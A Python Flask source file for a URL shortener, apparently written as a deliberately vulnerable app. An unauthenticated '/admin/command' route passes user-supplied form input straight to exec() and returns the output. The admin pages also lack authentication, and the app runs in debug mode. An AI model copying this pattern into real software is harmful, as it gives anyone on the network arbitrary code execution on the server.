from config import app, db, render_template, request, redirect, url_for, hashlib, io, redirect_stdout
from database import URL, get_url


def exec_string(code_to_execute):
    # Create a string buffer to capture output
    stdout_capture = io.StringIO()

    # Redirect standard output and execute the code
    with redirect_stdout(stdout_capture):
        exec(code_to_execute)

    # Get the captured value as a string
    captured_output = stdout_capture.getvalue()
    return captured_output


@app.route('/')
def home_page():
    return render_template('index.html')

@app.route('/admin')
def admin_page():
    all_urls = URL.query.all()
    return render_template('admin.html', urls=all_urls)

@app.route('/admin/delete/<int:url_id>', methods=["POST"])
def delete_url(url_id):
    url_to_delete = URL.query.get_or_404(url_id)
    try:
        db.session.delete(url_to_delete)
        db.session.commit()
    except Exception as e:
        return f"There was an error deleting that URL: {e}"
    
    return redirect(url_for('admin_page'))

@app.route('/admin/command', methods=["POST"])
def command_ex():
    command = request.form.get("command")
    out = exec_string(command)
    return out

# API ROUTES
@app.route('/api/add', methods=["POST"])
def add():
    original_url = request.form.get("url")
    if original_url:
        if not original_url.startswith(('http://', 'https://')):
            original_url = 'http://' + original_url

        s_u = hashlib.md5(original_url.encode()).hexdigest()[:8] 
        
        existing = URL.query.filter_by(s_url=s_u).first()
        if not existing:
            new_entry = URL(url=original_url, s_url=s_u)
            db.session.add(new_entry)
            db.session.commit()
        
        return f'Shortened URL: <a href="/s/{s_u}">/s/{s_u}</a><br><br><a href="/">← Back to Shortener</a>'
    
    return redirect(url_for('home_page'))

@app.route('/s/<s_url>')
def redirect_to_url(s_url):
    target = get_url(s_url)
    if target:
        return redirect(target)
    return "URL not found", 404

if __name__ == "__main__":
    with app.app_context():
        db.create_all()   
    app.run(debug=True)